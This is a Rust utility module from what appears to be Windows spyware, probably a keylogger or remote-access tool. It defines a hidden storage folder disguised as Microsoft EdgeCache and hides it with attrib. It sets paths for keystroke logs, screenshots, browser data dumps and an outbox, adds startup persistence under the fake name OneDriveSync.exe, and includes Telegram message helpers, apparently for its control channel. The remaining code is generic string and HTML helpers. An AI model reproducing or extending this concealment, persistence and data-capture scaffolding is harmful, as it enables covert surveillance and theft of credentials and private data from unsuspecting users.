//! Paths, logging and small shared helpers.

use chrono::Local;
use std::fs::OpenOptions;
use std::io::Write;
use std::sync::OnceLock;

pub const CREATE_NO_WINDOW: u32 = 0x0800_0000;

fn env_dir(name: &str) -> String {
    std::env::var(name).unwrap_or_else(|_| String::from("."))
}

static STORAGE_C: OnceLock<String> = OnceLock::new();

/// `%LOCALAPPDATA%\Microsoft\EdgeCache` – the hidden folder the tool keeps its data in.
pub fn storage() -> &'static str {
    STORAGE_C.get_or_init(|| {
        format!(
            "{}\\Microsoft\\EdgeCache",
            env_dir("LOCALAPPDATA")
        )
    })
}

pub fn screenshot_dir() -> String {
    format!("{}\\screenshots", storage())
}

pub fn outbox_dir() -> String {
    format!("{}\\outbox", storage())
}

pub fn state_path() -> String {
    format!("{}\\state.json", storage())
}

pub fn debug_log() -> String {
    format!("{}\\debug.log", storage())
}

pub fn keylog_buffer_path() -> String {
    format!("{}\\keylog_buffer.txt", storage())
}

pub fn browser_dump_dir() -> String {
    format!("{}\\browser_dump", storage())
}

pub fn browser_output_dir() -> String {
    format!("{}\\results", browser_dump_dir())
}

pub fn startup_folder() -> String {
    format!(
        "{}\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
        env_dir("APPDATA")
    )
}

pub fn startup_exe_path() -> String {
    format!("{}\\OneDriveSync.exe", startup_folder())
}

pub fn temp_dir() -> String {
    std::env::var("TEMP").unwrap_or_else(|_| storage().to_string())
}

pub fn computer_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Unknown-PC".to_string())
}

/// Create the hidden storage folders. Called once at startup.
pub fn ensure_storage() {
    let st = storage();
    if !std::path::Path::new(st).exists() {
        let _ = std::fs::create_dir_all(st);
        // Hide the folder so it blends in with the Edge cache.
        use std::os::windows::process::CommandExt;
        let _ = std::process::Command::new("cmd")
            .args(["/C", "attrib", "+h", st])
            .creation_flags(CREATE_NO_WINDOW)
            .spawn();
    }
    let _ = std::fs::create_dir_all(screenshot_dir());
    let _ = std::fs::create_dir_all(outbox_dir());
}

pub fn now_string() -> String {
    Local::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

/// Append a line to `debug.log`; never fails the caller.
pub fn log_message(message: &str) {
    let line = format!("[{}] {}\n", now_string(), message);
    if let Ok(mut f) = OpenOptions::new()
        .create(true)
        .append(true)
        .open(debug_log())
    {
        let _ = f.write_all(line.as_bytes());
    }
}

/// Python's `html.escape(text, quote=false)`: only `&`, `<` and `>`.
pub fn html_escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 8);
    for ch in text.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            _ => out.push(ch),
        }
    }
    out
}

/// Python's `html.escape(text)`: also escapes quotes.
#[allow(dead_code)]
pub fn html_escape_full(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 8);
    for ch in text.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#x27;"),
            _ => out.push(ch),
        }
    }
    out
}

/// Decode HTML entities (`&amp;`, `&lt;`, `&gt;`, `&quot;`, `&#39;`, `&#x27;`, ...)
/// back to the characters they stand for.
pub fn unescape_html(text: &str) -> String {
    if !text.contains('&') {
        return text.to_string();
    }
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(pos) = rest.find('&') {
        out.push_str(&rest[..pos]);
        let after = &rest[pos + 1..];
        // An entity is at most `&#x10FFFF;` – stop looking after 10 characters.
        let mut end: Option<usize> = None;
        for (i, ch) in after.char_indices().take(11) {
            if ch == ';' {
                end = Some(i);
                break;
            }
            if !(ch.is_ascii_alphanumeric() || ch == '#') {
                break;
            }
        }
        match end {
            Some(i) => {
                let name = &after[..i];
                let decoded = match name {
                    "amp" => Some('&'),
                    "lt" => Some('<'),
                    "gt" => Some('>'),
                    "quot" => Some('"'),
                    "apos" => Some('\''),
                    _ if name.starts_with('#') => {
                        let code = match name.strip_prefix("#x").or_else(|| name.strip_prefix("#X"))
                        {
                            Some(hex) => u32::from_str_radix(hex, 16).ok(),
                            None => name[1..].parse::<u32>().ok(),
                        };
                        code.and_then(char::from_u32)
                    }
                    _ => None,
                };
                match decoded {
                    Some(ch) => {
                        out.push(ch);
                        rest = &after[i + 1..];
                    }
                    None => {
                        // Not an entity we know: keep the '&' and move on.
                        out.push('&');
                        rest = after;
                    }
                }
            }
            None => {
                out.push('&');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

/// Convert a Telegram HTML message into plain text: supported tags are dropped
/// (`<br>` becomes a newline) and entities are decoded. Used when a message has to be
/// resent without `parse_mode` because Telegram rejected the markup, so the user never
/// sees raw `<b>` / `<code>` / `<pre>` tags in the chat.
pub fn html_to_plain(text: &str) -> String {
    static TAG_RE: OnceLock<regex::Regex> = OnceLock::new();
    let tag_re = TAG_RE.get_or_init(|| {
        regex::Regex::new(r"(?i)<\s*br\s*/?\s*>|</?[a-zA-Z][a-zA-Z0-9]*(?:\s[^<>]*)?/?>").unwrap()
    });
    let stripped = tag_re.replace_all(text, |caps: &regex::Captures| {
        let raw = caps.get(0).map(|m| m.as_str()).unwrap_or("");
        let body = raw
            .trim_start_matches('<')
            .trim_end_matches('>')
            .trim_start()
            .to_ascii_lowercase();
        if body == "br" || body == "br/" {
            "\n".to_string()
        } else {
            String::new()
        }
    });
    unescape_html(&stripped)
}

/// Constant-time string compare (equivalent of `hmac.compare_digest`).
pub fn ct_eq(a: &str, b: &str) -> bool {
    let (a, b) = (a.as_bytes(), b.as_bytes());
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for i in 0..a.len() {
        diff |= a[i] ^ b[i];
    }
    diff == 0
}

/// File-name portion of a path (Python's `os.path.basename`).
pub fn basename(path: &str) -> String {
    std::path::Path::new(path)
        .file_name()
        .map(|s| s.to_string_lossy().to_string())
        .unwrap_or_else(|| path.to_string())
}

/// Safe tail of a string (last `n` bytes, adjusted to a char boundary).
pub fn tail(text: &str, n: usize) -> String {
    let len = text.len();
    if len <= n {
        return text.to_string();
    }
    let mut start = len - n;
    while start < len && !text.is_char_boundary(start) {
        start += 1;
    }
    text[start..].to_string()
}

/// Safe head of a string (first `n` bytes, adjusted to a char boundary).
pub fn head(text: &str, n: usize) -> String {
    if text.len() <= n {
        return text.to_string();
    }
    let mut end = n;
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    text[..end].to_string()
}
